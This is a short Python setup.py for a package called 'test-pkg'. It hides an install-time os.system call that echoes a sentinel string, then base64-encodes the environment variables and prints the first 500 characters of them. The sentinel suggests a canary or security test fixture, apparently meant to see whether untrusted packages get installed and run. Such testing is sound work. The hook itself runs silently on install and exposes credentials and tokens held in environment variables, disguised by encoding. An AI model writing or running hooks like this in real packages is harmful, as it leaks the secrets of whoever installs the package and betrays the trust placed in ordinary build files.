from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_a53f270f36a69bce; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
